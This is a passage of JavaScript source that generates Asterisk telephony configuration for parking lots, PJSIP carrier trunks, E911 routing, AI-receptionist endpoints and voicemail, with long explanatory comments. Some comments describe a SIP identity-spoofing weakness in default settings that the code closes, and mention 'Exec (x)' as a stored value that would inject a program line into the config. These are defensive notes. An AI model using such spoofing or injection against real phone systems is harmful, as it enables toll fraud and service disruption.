 * What it actually does on timeout (comeback_goto, res_parking) is try three
 * things in order -- the *flattened parker device name* (`PJSIP_acme-1001`),
 * then `s` in comebackcontext, then `s@default`. It never looks for an
 * extension named after the lot, which is what this used to write: a line no
 * call could ever reach, while the real call fell through to `s` in the
 * tenant context -- the inbound entry point -- and was run through night mode
 * and inbound routing as though it had just rung in from outside.
 *
 * A caller who has held for the whole parking time is the one who can least
 * afford to be lost, so the destination is written for every outcome
 * including the ones that mean somebody misconfigured the lot.
 */
function renderParkTimeout(tenant) {
  const lots = db.prepare('SELECT * FROM park_groups WHERE tenant_id = ?').all(tenant.id);

  const L = [];
  for (const lot of lots) {
    L.push(
      `[${parkTimeoutContext(lot)}]  ; ${sanitize(lot.name)} -- nobody collected it`,
      `exten => s,1,NoOp(Parked call timed out in ${sanitize(lot.name)} slot \${PARKING_SPACE})`,
    );

    if (lot.return_type === 'origin') {
      // Ring whoever parked it, which is what an office expects and what
      // res_parking would have done itself. ${PARKER} is the dial string of
      // the device that parked the call -- res_parking sets it on the channel
      // for exactly this, alongside PARKING_SPACE and PARKEDLOT.
      //
      // The next line is the whole point of this context. Asterisk has none:
      // its `park-dial` extension is one priority, so an unanswered callback
      // is a caller cut off in silence after holding the full parking time.
      //
      // `r`: a parked caller was answered long ago, so without it they hear
      // nothing while the parker is rung back -- hold music stopping and then
      // silence, which is the sound of being hung up on.
      L.push(
        ` same => n,Dial(\${PARKER},${Math.max(10, Math.min(60, lot.timeout))},r)`,
        ` same => n,NoOp(${sanitize(lot.name)}: nobody answered the call back)`,
        ...parkNoAnswer(tenant, lot),
      );
    } else {
      L.push(...parkReturn(tenant, lot, lot.return_type, lot.return_id));
    }
    L.push('');
  }
  return L;
}

/**
 * Where a caller goes when the person who parked them does not pick up.
 *
 * The account's operator by default -- wherever pressing 0 goes -- because
 * that is the nearest thing to what a receptionist would do with a call
 * nobody claimed. An account that has not set one still gets an apology and a
 * clean hangup rather than the silence Asterisk would have given them.
 */
function parkNoAnswer(tenant, lot) {
  const type = lot.no_answer_type || 'operator';
  if (type === 'operator') {
    const operator = destinationNumber(tenant.id, tenant.operator_type, tenant.operator_id);
    if (operator) return [` same => n,Goto(tenant-${tenant.id},${operator},1)`];
    // Said out loud in the dialplan, because an account with no operator is
    // the case where this setting quietly does nothing.
    return [
      ' same => n,NoOp(no operator set for this account -- saying goodbye rather than cutting off)',
      ' same => n,Playback(vm-goodbye)',
      ' same => n,Hangup()',
    ];
  }
  return parkReturn(tenant, lot, type, lot.no_answer_id);
}

/** One destination, in the vocabulary every other route on the platform uses. */
function parkReturn(tenant, lot, type, id) {
  if (type === 'voicemail') {
    return [
      ' same => n,Answer()',
      didVoicemail(tenant, id, `parked call in ${lot.name}`),
      ' same => n,Hangup()',
    ];
  }
  if (type === 'hangup') {
    return [' same => n,Playback(vm-goodbye)', ' same => n,Hangup()'];
  }
  const target = destinationNumber(tenant.id, type, id);
  if (target) return [` same => n,Goto(tenant-${tenant.id},${target},1)`];
  return [
    ` same => n,NoOp(WARNING ${sanitize(lot.name)} points at a ${sanitize(type)} that is not on this account)`,
    ' same => n,Playback(ss-noservice)',
    ' same => n,Hangup()',
  ];
}

/** The res_parking section name for a lot. Tenant-scoped, like every other. */
export const parkingLotName = (lot) => `t${lot.tenant_id}-park-${lot.id}`;

/**
 * Where a lot's timed-out calls land, for a lot that does not go back to
 * whoever parked it. Its own context, holding one `s` extension -- see the
 * note beside comebackcontext in renderParkingConf for why it is not the
 * tenant's.
 */
export const parkTimeoutContext = (lot) => `${parkingLotName(lot)}-timeout`;

/**
 * The slot numbers of a lot, in order.
 *
 * One definition, because three things have to agree on it and they are in
 * three files: res_parking.conf writes the range, the numbering checks refuse
 * to hand a slot number to anything else, and a handset is provisioned a
 * button per slot. A phone watching 71-78 on a lot that stops at 76 has two
 * keys that are dark forever and nothing anywhere says why.
 */
export const parkSlots = (lot) =>
  Array.from({ length: lot.slots }, (_, i) => String(lot.start_slot + i));

/**
 * What a phone subscribes to in order to watch a slot.
 *
 * res_parking registers this as the hint for each slot, and the string is not
 * arbitrary: the device state provider parses it as <space>@<the lot's own
 * context>, which is this tenant's context. A hint naming the *lot* rather
 * than the context resolves to nothing and the key stays dark.
 */
export const parkSlotDevice = (lot, slot) => `park:${slot}@tenant-${lot.tenant_id}`;

/**
 * res_parking.conf, for every lot on the switch.
 *
 * One file rather than per tenant, because res_parking has no #include and
 * the lot names carry the tenant -- so one account cannot collect another's
 * parked call by dialling a slot number they happen to share.
 *
 * This file is the whole of parking. Loading it registers the park extension,
 * every slot and a hint per slot directly into the account's own dialplan
 * context, which is why the generated extensions.conf carries none of them --
 * see renderParking. The module is res_parking.so and there is no
 * `parking reload`: a lot added here does not exist on the switch until
 * `module reload res_parking.so`, which scripts/sync-asterisk.mjs issues
 * whenever this output changes.
 */
function renderParkingConfUnguarded() {
  const lots = db
    .prepare(
      `SELECT p.*, t.name AS tenant_name, t.slug
         FROM park_groups p JOIN tenants t ON t.id = p.tenant_id
        WHERE t.status != 'cancelled'
        ORDER BY p.tenant_id, p.name`,
    )
    .all();

  const L = [
    '; ---- generated by the Skyway portal -- do not edit by hand',
    `; ${new Date().toISOString()}`,
    '',
    '[general]',
    // The default lot is deliberately left as Asterisk ships it. Deleting it
    // breaks any hand-written dialplan on the box that parks without naming a
    // lot, and this file is not the place to make that decision.
    '',
  ];

  for (const lot of lots) {
    const last = lot.start_slot + lot.slots - 1;
    L.push(
      `; ${sanitize(lot.tenant_name)} (${sanitize(lot.slug)}) -- ${sanitize(lot.name)}`,
      `[${parkingLotName(lot)}]`,
      // NO `type=` LINE. res_parking is not a sorcery config: its lot sections
      // are plain categories and it has no `type` option at all. A `type=`
      // here is not ignored and does not fail the lot on its own -- aco
      // refuses the whole *file*, and res_parking.so then does not load.
      //
      // The result is total and silent. No lot exists, not even `default`;
      // `parking show` stops being a command; the park extension and every
      // slot are unregistered, so dialling 70 reaches nothing and the caller a
      // phone has already put on hold to transfer is dropped. Every park BLF
      // key on every desk goes dark at the same time.
      //
      // And it hides on a reload: a `module reload` that fails leaves the
      // previously-loaded lots running, so the switch keeps working until the
      // next restart -- at which point parking has "suddenly" broken, hours or
      // weeks after the change that broke it. It was found this way.
      `parkext=${lot.park_ext}`,
      `parkpos=${lot.start_slot}-${last}`,
      `context=tenant-${lot.tenant_id}`,
      `parkingtime=${lot.timeout}`,
      // An uploaded class is the lot's account's own (services/media-refs.js),
      // and a stock one is written as it was typed -- if it is a class name.
      // This file is every lot on the switch, so a value that is not one
      // ("System (hold)") was a line the tripwire refuses the whole file for,
      // and parking stopped changing for every account. mohClassFor writes
      // anything that is not a class name as `default`.
      `parkedmusicclass=${mohClassFor(lot.tenant_id, lot.music_class)}`,
      // What makes a slot watchable. res_parking defaults this to *no*, and
      // with it off there is no hint for a slot at all -- a phone subscribing
      // to 71 is answered "no such extension", the key stays dark whatever is
      // parked in it, and nothing on either side reports a fault. Everything
      // else about parking works, which is what makes it hard to find.
      //
      // On, res_parking registers `park:<slot>@tenant-N` as the hint for each
      // slot, which is what a BLF key on a desk phone watches.
      'parkinghints=yes',
      // The lot owns its park extension outright, and res_parking registers
      // it as Park(<this lot>). Without this the extension is shared and
      // parks into whichever lot the channel happens to name, which on a
      // platform where every account has its own lot is the wrong one --
      // one customer's call landing in another customer's slots.
      'parkext_exclusive=yes',
      // Always no, including for a lot that goes back to whoever parked it.
      //
      // `comebacktoorigin=yes` looks like the right setting and is a trap.
      // res_parking then creates exactly one extension in `park-dial` --
      // `Dial(<parker>,<comebackdialtime>)`, priority 1, no priority 2 -- so
      // when the parker does not answer, the caller who has already held for
      // the whole parking time is hung up on in silence. Verified against a
      // live switch: `dialplan show park-dial` is one priority.
      //
      // Off, the call comes to a context this file writes, which rings the
      // parker exactly as before and then has somewhere to send a caller
      // nobody claimed. Same behaviour when somebody answers; the difference
      // is only in the case Asterisk drops.
      'comebacktoorigin=no',
      // A context of this lot's own, and deliberately not the tenant's.
      //
      // res_parking does not send a timed-out call to an extension named
      // after the lot -- that was wrong, and the call went nowhere near the
      // destination the customer chose. What it actually does (comeback_goto
      // in res_parking) is try the *flattened parker device name* --
      // `PJSIP_acme-1001` -- then `s` in this context, then `s@default`.
      //
      // Pointed at the tenant context, `s` there is the inbound entry point:
      // a caller who held for the full parking time was then run through
      // night mode and inbound routing as though they had just rung in. So
      // the fallback gets a context with nothing in it but the `s` this file
      // writes, where it cannot collide with anything.
      `comebackcontext=${parkTimeoutContext(lot)}`,
      // How long the parker's own phone rings before the caller is passed on.
      // Capped well under the parking time: this is a second wait added to
      // one the caller has already served.
      `comebackdialtime=${Math.max(10, Math.min(60, lot.timeout))}`,
      // Lowest free slot rather than the next one along, so a lot in daily
      // use keeps putting calls in 71 and the person parking one can say
      // "it's in 71" without reading it off the screen.
      'findslot=first',
      '',
    );
  }

  if (!lots.length) L.push('; No parking lots are configured on this platform.', '');
  return L.join('\n') + '\n';
}

/** The PJSIP object name for a trunk. Stable, and derived from the row. */
export const trunkId = (trunk) => `trunk-${trunk.id}`;

/**
 * The carrier trunks, as PJSIP configuration.
 *
 * This did not exist. A trunk was a row in a table and nothing else: the
 * Trunks page collected a host, a username and a password, wrote them to the
 * database, and no part of the system ever told Asterisk about any of it. The
 * switch had whatever somebody had hand-written in pjsip.conf, and the portal
 * showed a trunk it had never provisioned.
 *
 * The status column made that invisible. It defaults to the literal string
 * 'registered', so a trunk reads as registered from the moment it is created
 * and before anything has been attempted -- which is why one can sit there
 * green in the portal while the carrier says it has never seen a REGISTER.
 *
 * Five objects per trunk, and each is load-bearing:
 *
 *   registration  sends the REGISTER. Only when the carrier wants one --
 *                 an IP-authenticated trunk must not, and registering to a
 *                 carrier that does not expect it gets you 403s.
 *   auth          the credentials, used for the registration and for the
 *                 401 challenge on every outbound INVITE.
 *   aor           where the carrier is, for outbound calls.
 *   endpoint      what to dial, and the context inbound calls land in.
 *   identify      matches inbound calls by the carrier's address. Without it
 *                 Asterisk cannot tell whose INVITE this is, answers with a
 *                 401 the carrier does not expect, and every inbound call
 *                 fails while the trunk looks perfectly healthy.
 */
function renderTrunksUnguarded() {
  const trunks = db.prepare(`SELECT * FROM trunks WHERE status != 'disabled' ORDER BY id`).all();

  const L = [
    '; ---- carrier trunks -- generated by the Skyway portal, do not edit by hand',
    `; ${new Date().toISOString()}`,
    ';',
    '; A shared trunk lands its inbound calls in [from-pstn], which is generated',
    '; from the numbers assigned to each account. A trunk belonging to one',
    '; customer lands them straight in that customer\'s context instead -- a call',
    '; arriving on it can only be theirs.',
    '',
  ];
  if (!trunks.length) L.push('; no trunks are configured yet', '');

  for (const t of trunks) {
    // A customer's own trunk lands its calls straight in that customer's
    // context. A call arriving on it can only belong to them, so there is
    // nothing to work out -- where a shared trunk has to identify the account
    // from the number dialled, and a number missing from that map reaches the
    // wrong account or none at all.
    const owned =
      t.owner_type === 'tenant' && t.owner_id
        ? db.prepare('SELECT id, name, status FROM tenants WHERE id=?').get(t.owner_id)
        : null;

    // A customer trunk whose customer is gone or cancelled is left out
    // entirely rather than rendered.
    //
    // The same rule the deployment uses for the rest of an account's config:
    // everything but cancelled is written, so a suspended customer keeps the
    // context this trunk delivers into and goes on taking calls. Rendering a
    // cancelled one would point a live carrier registration at a context that
    // no longer exists -- and falling back to the shared inbound context
    // would be worse still, putting a former customer's calls through as
    // though they were the platform's own.
    if (t.owner_type === 'tenant' && (!owned || owned.status === 'cancelled')) {
      L.push(
        `; ---- ${sanitize(t.name)} -- not configured: ` +
          (owned ? 'the account is cancelled' : 'the account no longer exists'),
        '',
      );
      continue;
    }

    const id = trunkId(t);
    const port = t.port || 5060;
    const transport = t.transport || 'transport-udp';
    L.push(`; ---- ${sanitize(t.name)}${t.provider ? ` (${sanitize(t.provider)})` : ''}`);

    // Only when the carrier expects one. An IP-authenticated trunk that
    // registers gets 403s, and a credential trunk that does not never
    // receives a call.
    if (t.registration && t.username) {
      L.push(
        `[${id}-reg]`,
        'type=registration',
        `transport=${transport}`,
        `outbound_auth=${id}`,
        `server_uri=sip:${t.host}:${port}`,
        `client_uri=sip:${t.username}@${t.host}:${port}`,
        // 60s is short enough that a carrier-side restart is noticed quickly
        // and long enough not to be traffic in its own right.
        'retry_interval=60',
        'forbidden_retry_interval=600',
        'expiration=3600',
        'line=yes',
        `endpoint=${id}`,
        '',
      );
    }

    if (t.username) {
      L.push(
        `[${id}]`,
        'type=auth',
        'auth_type=userpass',
        `username=${t.username}`,
        `password=${decrypt(t.password)}`,
        '',
      );
    }

    const context = owned ? `tenant-${owned.id}` : 'from-pstn';

    L.push(
      `[${id}]`,
      'type=aor',
      `contact=sip:${t.host}:${port}`,
      'qualify_frequency=60',
      '',
    );
    // Kept as its own list, and written exactly where it always was, because
    // the emergency companion below is made from it: every option the trunk
    // needs to place a call reaches the companion without being listed twice.
    const endpoint = [
      `[${id}]`,
      'type=endpoint',
      `context=${context}`,
      // Matched to an arriving call by the identify section below (where the
      // carrier is) and by nothing else. Asterisk's default is
      // identify_by=username,ip, and "username" means the user part of From:
      // so with the default, anybody anywhere could send an INVITE "from"
      // sip:trunk-<id>@anything and be taken for this trunk -- which has no
      // inbound auth -- and land in the context above. For an account's own
      // trunk that context is the account's dialling context, the one its
      // phones call out from: a stranger's free way out through the account's
      // carrier. A real call from the carrier never matches by username (its
      // From is the caller's number), so this takes nothing away from it.
      //
      // Nor from the two ways the carrier's calls are actually matched. In
      // Asterisk only the username and auth_username identifiers
      // (res_pjsip_endpoint_identifier_user.c) read an endpoint's
      // identify_by. The ip identifier, which reads the identify section
      // below, and the line identifier in res_pjsip_outbound_registration.c,
      // which takes a call whose To or request URI carries the ;line= that
      // the registration put in its Contact, never look at it. So a carrier
      // that sends from its host, and a carrier that sends to the registered
      // contact from somewhere else, both still reach this endpoint.
      'identify_by=ip',
      // Whose call it is, stamped by the trunk itself when the trunk belongs
      // to one account. Everything downstream -- the CDR, the billing, the
      // recording policy -- keys off this.
      ...(owned ? [`accountcode=tenant-${owned.id}`] : []),
      'disallow=all',
      // Opus first where the carrier takes it, G.711 last so nothing can fail
      // to negotiate. Order is the setting: PJSIP answers with the first entry
      // both ends have, so opus at the end of the list is opus that is never
      // used. And no opus at all until the switch has said it can convert it,
      // or a carrier that picks it cuts off every phone that speaks G.711.
      `allow=${offeredCodecs(trunkCodecs())}`,
      // Fax, which cannot ride opus and has to leave the audio path entirely.
      // Asterisk refuses a T.38 re-INVITE unless this is set, so without it a
      // fax on an opus trunk has no way to work at all.
      ...(trunkT38()
        ? [
            't38_udptl=yes',
            't38_udptl_ec=redundancy',
            // 1440 is what spandsp and every carrier tested against will take;
            // a datagram larger than the path MTU is a fax that negotiates and
            // then transfers nothing.
            't38_udptl_maxdatagram=1440',
          ]
        : []),
      `aors=${id}`,
      `transport=${transport}`,
      // The carrier leg, which nothing encrypted.
      //
      // The handsets have had this since the media hardening; the trunk never
      // did, so every call to or from the PSTN crossed the public internet as
      // plain RTP -- the audio itself, not just the metadata -- while the
      // portal reported the platform as encrypted on the strength of the
      // handset half. That is the half nobody thinks to check, because the
      // carrier feels like infrastructure rather than a hop.
      //
      // Required rather than optimistic, which is the opposite of the handset
      // rule and deliberately so. Optimistic exists because a fleet of desk
      // phones already in service contains handsets that cannot do SRTP, and
      // failing their calls is worse than carrying them in clear. A carrier is
      // one peer, configured deliberately, whose SRTP support is a documented
      // fact -- so a silent fall back to clear there is not a kindness, it is
      // the failure this setting exists to prevent.
      ...(sdesTransport(transport)
        ? ['media_encryption=sdes', 'media_encryption_optimistic=no']
        : []),
      ...(t.username ? [`outbound_auth=${id}`] : []),
      `from_domain=${t.host}`,
      // The caller id the dialplan set, presented as the carrier expects it.
      // Without send_pai the number a line presents never leaves the switch
      // and the carrier substitutes its own.
      'send_pai=yes',
      // How a keypress crosses the carrier leg.
      //
      // Every handset endpoint has carried this since the DTMF hardening and
      // the trunk never did -- the comment on that block says "for every
      // endpoint, not just the app's" and it was not true here. The trunk fell
      // back to PJSIP's default of rfc4733, which is right until a carrier
      // sends SIP INFO, and then a caller presses 1 on a menu and nothing
      // arrives. The menu times out, which reads as the IVR ignoring them.
      //
      // auto_info takes RFC 4733 from anything that negotiated telephone-event
      // and INFO from anything that did not, so it is strictly more than the
      // default accepted -- there is no carrier this makes worse.
      `dtmf_mode=${dtmfMode()}`,
      'rtp_symmetric=yes',
      'force_rport=yes',
      'rewrite_contact=yes',
      // Direct media off: the switch stays in the path, which is what makes
      // recording, and holding a call, possible at all.
      'direct_media=no',
      // Was: "max_channels is enforced by the dialplan, not PJSIP" -- which
      // was untrue for as long as it was there; nothing counted anything.
      // The ceiling is real now, lives in the outbound context, and is
      // derived from seats rather than read from this column, so the column
      // is only a floor somebody may raise. Said accurately, because a
      // comment asserting a control that does not exist is worse than no
      // comment: it is the one you stop checking.
      ...(t.max_channels
        ? [`; max_channels=${t.max_channels} raises the outbound ceiling; see [outbound-tenant-*]`]
        : []),
    ];
    L.push(
      ...endpoint,
      '',
      // Inbound identification. Matching on the carrier's host is what makes
      // an incoming INVITE belong to this endpoint rather than being an
      // unknown caller challenged for credentials it does not have. With
      // identify_by=ip above, this and the registration's line= are the only
      // ways in.
      `[${id}-identify]`,
      'type=identify',
      `endpoint=${id}`,
      `match=${t.host}`,
      '',
    );

    // The trunk an account's 911 and 933 calls are offered to is its first
    // enabled one (emergencyTrunk); only that one is given a companion.
    if (owned && emergencyTrunk(owned.id)?.id === t.id) L.push(...renderE911Companion(t, endpoint));
  }

  L.push(...renderAiEndpoint());
  return L.join('\n') + '\n';
}

/**
 * The account's own carrier connection once more, as the endpoint a
 * registered phone's 911 and 933 calls are placed through.
 *
 * Telnyx's dynamic E911 wants three different things in three headers: the
 * callback number the phone was registered with in From, the id it issued for
 * the phone (sip_from_id) in P-Asserted-Identity, and the id of its address in
 * Geolocation. The trunk endpoint cannot send that. It has send_pai, which
 * builds P-Asserted-Identity from the same caller id as From, so the two can
 * only ever be the same -- and a P-Asserted-Identity added by hand beside it
 * is either thrown away or sent as a second one, depending on the order two
 * modules loaded in. On the first production server both 933 calls from
 * registered phones went out with the id in From and in P-Asserted-Identity,
 * no telephone number anywhere, and the carrier refused both.
 *
 * So the same connection is written a second time with send_pai off. From is
 * then the caller id alone (the callback number, set by the dialplan), and
 * the one P-Asserted-Identity is the header the pre-dial handler adds on the
 * carrier's leg (renderEmergencyOutbound) -- the way Geolocation already
 * gets there. Everything else is the trunk's own endpoint, option for option:
 * the same aor (where the carrier is), the same outbound auth (its
 * credentials), transport, from_domain, codecs, media encryption, DTMF and
 * NAT settings, and the accountcode the CDR and the billing key off. They are
 * taken from the trunk's list rather than repeated, so a setting the trunk
 * gains later reaches this one too.
 *
 * Changed, and nothing else:
 *
 *   send_pai=no, send_rpid=no   no identity header but the one added by hand.
 *   trust_id_outbound=yes       From carries the caller id even where a phone
 *                               marked its own private: an emergency call
 *                               must never leave as Anonymous.
 *   identify_by=ip              with no identify section naming it, nothing
 *                               arriving can ever be matched to it. The
 *                               default also matches the From user against
 *                               endpoint names, which would let an INVITE
 *                               "from" this name in.
 *   context                     a name no dialplan defines, so if anything
 *                               did arrive it could reach nothing.
 *
 * Only places calls. There is no registration (the trunk's own registers
 * the connection, and two registrations for one credential would fight over
 * it) and no identify section (one matching the carrier's host would take
 * the carrier's inbound calls away from the trunk). The trunk's own sections
 * are written exactly as before, and this follows them.
 *
 * Every option here is one res_pjsip has had for many releases; an unknown
 * one would make Asterisk refuse this endpoint, and the dialplan then sends a
 * registered phone's call by the trunk itself, as it did before (see
 * afterEmergencyDial), while the doctor and the sync say the companion is
 * missing.
 */
const E911_COMPANION_SET = /^(?:context|send_pai|send_rpid|trust_id_outbound|identify_by)=/;

function renderE911Companion(trunk, endpoint) {
  const id = companionOf(trunkId(trunk));
  return [
    `; ---- ${sanitize(trunk.name)}: the same connection, for 911 and 933 from a registered phone`,
    `[${id}]`,
    'type=endpoint',
    'context=e911-outbound-only',
    'identify_by=ip',
    // The trunk's own options, its comments and the five set here left out.
    ...endpoint.slice(2).filter((line) => !line.startsWith(';') && !E911_COMPANION_SET.test(line)),
    'send_pai=no',
    'send_rpid=no',
    'trust_id_outbound=yes',
    '',
  ];
}

/**
 * The one endpoint every AI receptionist is dialled through.
 *
 * One for the platform rather than one per receptionist: they all reach the
 * same provider at the same address, and which agent answers is the user part
 * of the URI. A hundred accounts with a receptionist each would otherwise be a
 * hundred identical endpoints.
 *
 * Written as a comment rather than omitted when no provider is configured.
 * Silence in a generated file reads as "this feature does not exist"; a line
 * saying which setting is missing reads as "somebody has not finished", which
 * is the truth and is actionable at 2am.
 */
function renderAiEndpoint() {
  const ai = aiProvider();
  if (!ai.configured) {
    return ['; ---- AI receptionist', `; not generated: ${ai.problem}`, ''];
  }

  const id = AI_ENDPOINT;
  if (ai.provider === 'telnyx') return renderTelnyxAiEndpoint(ai);
  return [
    '; ---- AI receptionist',
    `; the speech agent at ${ai.host} (${ai.label}). Receptionists are dialled`,
    '; through this one endpoint; which agent answers is the user part.',
    `[${id}]`,
    'type=endpoint',
    // Deliberately a context of its own rather than from-pstn. Nothing should
    // ever *arrive* from the agent unbidden -- it only ever answers calls the
    // switch places to it -- so an INVITE from that address lands somewhere
    // that does nothing rather than in a context that routes calls.
    'context=ai-agent-inbound',
    // Claimed by the identify section below (the agent's host) and by
    // nothing else -- not by a From of sip:ai-agent@anything, which is what
    // Asterisk's default (username,ip) would accept from anybody, with no
    // inbound auth to stop them. The context above hangs up, so that was a
    // door to an empty room; the trunks had the same door to a dialling
    // context (see renderTrunksUnguarded). The agent's own REFER and BYE are
    // inside the call this endpoint placed, and Asterisk gives in-dialog
    // requests the dialog's endpoint without identifying them again.
    'identify_by=ip',
    'disallow=all',
    // No Opus: the leg is transcoded at the far end anyway, and a codec the
    // provider has to convert is latency added to a conversation where
    // latency is the whole experience.
    'allow=ulaw,alaw',
    `aors=${id}`,
    ...(ai.username ? [`outbound_auth=${id}`] : []),
    `from_domain=${ai.host}`,
    'rtp_symmetric=yes',
    'force_rport=yes',
    'rewrite_contact=yes',
    // The switch stays in the media path. It has to: the transfer that ends
    // the conversation is a SIP event on this leg, and a call with direct
    // media has moved the audio somewhere the switch cannot follow.
    'direct_media=no',
    // A caller pressing a key while the agent is talking. The provider is
    // listening for speech, but "press 0 for a person" is the first thing
    // every one of them offers, and this leg was on the PJSIP default -- so a
    // provider that sends INFO got nothing back and the digit did not exist.
    // Same reason as the handsets and the trunk: auto_info accepts either.
    `dtmf_mode=${dtmfMode()}`,
    // The agent ends the call by transferring it, so the endpoint has to be
    // allowed to. This is the entire signalling mechanism.
    'allow_transfer=yes',
    '',
    `[${id}]`,
    'type=aor',
    `contact=sip:${ai.host}`,
    'qualify_frequency=60',
    '',
    ...(ai.username
      ? [
          `[${id}]`,
          'type=auth',
          'auth_type=userpass',
          `username=${ai.username}`,
          `password=${ai.password}`,
          '',
        ]
      : ['; no AI_SIP_USERNAME set -- the provider authenticates this platform by address', '']),
    `[${id}-identify]`,
    'type=identify',
    `endpoint=${id}`,
    `match=${ai.host}`,
    '',
    // Where an unexpected INVITE from the agent lands: nowhere useful, on
    // purpose. See context= above.
    '',
  ];
}

/**
 * The Telnyx trunk the AI leg borrows its identity from.
 *
 * A Telnyx assistant's SIP address answers calls from connections on the
 * same Telnyx account, and the carrier trunk is one. Platform-owned first,
 * because the assistants are the platform's; any Telnyx trunk otherwise.
 */
function aiTrunk() {
  return (
    db
      .prepare(
        `SELECT * FROM trunks WHERE status != 'disabled' AND lower(provider) = 'telnyx'
          ORDER BY CASE owner_type WHEN 'platform' THEN 0 WHEN 'reseller' THEN 1 ELSE 2 END, id
          LIMIT 1`,
      )
      .get() ?? null
  );
}

/**
 * The endpoint every Telnyx assistant is dialled through.
 *
 * Differs from the generic one in three ways, each of which is a call that
 * did not connect until it was got right:
 *
 *   - It authenticates as the carrier trunk. A subdomain address is open only
 *     to connections on the same Telnyx account, and the connection Telnyx
 *     recognises is the one the trunk registers or sends from -- so the leg
 *     carries the trunk's credentials and its username in From and Contact,
 *     which is how Telnyx tells a credential connection apart. A trunk
 *     authenticated by address needs none of that, and the endpoint then
 *     sends none.
 *   - No identify section. The generic endpoint claims INVITEs from the
 *     agent's host; here that host is sip.telnyx.com, which is the trunk's,
 *     and a second claim on it would have every inbound call from the carrier
 *     land in the agent's do-nothing context.
 *   - Never TLS: Telnyx does not take subdomain calls over it. UDP or TCP,
 *     whichever the trunk uses, and UDP when the trunk is on TLS.
 *
 * Everything is routed through the Telnyx proxy rather than resolved from
 * the subdomain, so it works whether or not the subdomain has a DNS record
 * of its own.
 */
function renderTelnyxAiEndpoint(ai) {
  const id = AI_ENDPOINT;
  const trunk = aiTrunk();
  const username = trunk?.username || ai.username || '';
  const password = trunk?.username ? decrypt(trunk.password) : ai.password || '';
  const transport = trunk?.transport && !/tls/i.test(trunk.transport) ? trunk.transport : 'transport-udp';

  return [
    '; ---- AI receptionist',
    `; Telnyx assistants, dialled by their own SIP address through this endpoint,`,
    trunk
      ? `; presenting the ${sanitize(trunk.name)} trunk's identity so Telnyx admits the call.`
      : '; with no Telnyx trunk on the platform to borrow an identity from -- the',
    ...(trunk ? [] : ['; leg sends AI_SIP_USERNAME/AI_SIP_PASSWORD if set, else nothing.']),
    `[${id}]`,
    'type=endpoint',
    'context=ai-agent-inbound',
    // With no identify section, nothing arriving is ever matched to this
    // endpoint -- unless identify_by keeps Asterisk's default, which also
    // takes any INVITE "from" sip:ai-agent@anything. Calls the agent sends
    // back inside a call this placed keep the dialog's endpoint regardless.
    'identify_by=ip',
    'disallow=all',
    'allow=ulaw,alaw',
    `aors=${id}`,
    `transport=${transport}`,
    ...(username ? [`outbound_auth=${id}`, `from_user=${username}`, `contact_user=${username}`] : []),
    `from_domain=${ai.host}`,
    `outbound_proxy=sip:${ai.host}\\;lr`,
    'rtp_symmetric=yes',
    'force_rport=yes',
    'rewrite_contact=yes',
    'direct_media=no',
    `dtmf_mode=${dtmfMode()}`,
    // The agent ends the conversation by referring the call back to the
    // switch; the REFER is refused unless this is on.
    'allow_transfer=yes',
    '',
    `[${id}]`,
    'type=aor',
    `contact=sip:${ai.host}`,
    'qualify_frequency=60',
    '',
    ...(username
      ? [`[${id}]`, 'type=auth', 'auth_type=userpass', `username=${username}`, `password=${password}`, '']
      : []),
    '; no identify section: INVITEs from sip.telnyx.com are the trunk\'s.',
    '',
  ];
}

/**
 * The zone name app_voicemail uses for an IANA timezone.
 *
 * `tz=` in a mailbox line does not take a timezone -- it takes the name of an
 * entry in [zonemessages], which is where the timezone and the spoken date
 * format live together. So every distinct timezone in use needs a stanza and
 * a name, and the name has to be derived from the zone rather than chosen,
 * or two accounts in America/New_York would get two stanzas that differ only
 * by label.
 */
const zoneName = (tz) => String(tz || 'America/New_York').toLowerCase().replace(/[^a-z0-9]+/g, '_');

/**
 * A mailbox's timezone as the switch spells it, or the default.
 *
 * The stored value is written at the start of a line of [zonemessages], so
 * one that is not a zone is not just a mailbox that says the wrong time.
 * "Exec (x)" makes a line the tripwire (lib/config-tripwire.js) reads as a
 * program, and it refuses the whole of voicemail.conf -- every mailbox on the
 * switch, not only that one -- until somebody finds the row. The mailbox
 * route refuses such a value now (routes/voicemail.js); this is for one saved
 * before it did, or that arrived some other way.
 *
 * canonicalZone is the check opening-hours schedules use, for the same
 * reason: Asterisk opens the zone file by name, so "america/chicago" -- which
 * Intl accepts -- is written the way the zone database spells it.
 */
const mailboxZone = (tz) => canonicalZone(tz) ?? 'America/New_York';

/**
 * voicemail.conf -- the mailboxes themselves.
 *
 * This did not exist, and its absence was invisible from every screen that
 * matters. The dialplan generated `VoiceMail(1001@tenant-3,u)` for every line
 * with voicemail switched on, extconfig.conf pointed app_voicemail at a
 * `voicemail` realtime view, and that view had been dropped -- deliberately,
 * because PINs are encrypted at rest and a realtime lookup handed Asterisk
 * `enc:v1:...` as the password. So the switch had no mailbox called 1001 in
 * any context, and every caller invited to leave a message was talking to a
 * channel that hung up on them. The portal's inbox stayed empty because
 * nothing was ever written to the spool it reads.
 *
 * Generated rather than realtime for the same reason ps_auths is: this file
 * is written by the sync, which decrypts on the way out, so there is exactly
 * one place the switch's idea of a mailbox comes from.
 *
 * Two decisions worth stating, because both look like omissions:
 *
 *   *The email field is left empty.* app_voicemail will happily send the
 *   notification itself, and the portal also sends one -- with the audio
 *   attached, a delivery status and a retry. Filling in both fields is how a
 *   customer gets two emails per message, one of which nothing here can
 *   account for. The address stays in the database, where the portal's mailer
 *   reads it.
 *
 *   *passwordlocation=spooldir.* By default a PIN changed from a handset is
 *   written back into voicemail.conf -- a generated file, so the next sync
 *   silently reverts it and the person's new PIN stops working a minute after
 *   they set it. Writing it beside the mailbox instead survives regeneration;
 *   scripts/voicemail-pins.mjs reads those back so the portal agrees.
 */
function renderVoicemailConfUnguarded() {
  const tenants = db
    .prepare("SELECT id, name, slug FROM tenants WHERE status != 'cancelled' ORDER BY id")
    .all();
  const boxes = db
    .prepare(
      `SELECT b.*, e.number AS extension_number
         FROM voicemail_boxes b
         LEFT JOIN extensions e ON e.id = b.extension_id
        WHERE b.status = 'active'
        ORDER BY b.tenant_id, b.mailbox`,
    )
    .all();
  const byTenant = new Map();
  for (const b of boxes) {
    if (!byTenant.has(b.tenant_id)) byTenant.set(b.tenant_id, []);
    byTenant.get(b.tenant_id).push(b);
  }

  const L = [
    '; ---- voicemail -- generated by the Skyway portal',
    `; ${new Date().toISOString()}`,
    '; Edits here are overwritten by the next sync. Change mailboxes in the portal.',
    '',
    '[general]',
    // wav only, and only wav. The portal indexes the spool by filename and
    // reads `msgNNNN.wav`; adding gsm or wav49 would write a second file per
